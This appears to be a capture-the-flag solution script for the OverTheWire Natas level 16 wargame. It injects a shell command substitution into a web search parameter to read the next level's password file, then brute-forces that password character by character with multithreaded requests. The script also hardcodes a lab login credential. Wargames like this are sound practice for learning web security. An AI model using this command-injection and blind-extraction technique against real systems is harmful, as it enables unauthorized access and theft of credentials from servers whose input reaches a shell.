import requests
import string
from multiprocessing.pool import ThreadPool
from itertools import compress

url = 'http://natas16.natas.labs.overthewire.org'
search = string.ascii_letters + string.digits
in_dict = 'unauthorized'

result = ''

def f(c):
    needle = f'$(grep -E ^{result}{c}.* /etc/natas_webpass/natas17){in_dict}'
    r = requests.get(
        url,
        auth=('natas16', 'hPkjKYviLQctEW33QmuXL6eDVfMW4sGo'),
        params={"needle": needle},
    )
    return in_dict not in r.text

while len(result) < 32:
    with ThreadPool(len(search)) as pool:
        filter_list = pool.map(f, search)

    result += list(compress(search, filter_list))[0]
    print(len(result))

print(result)
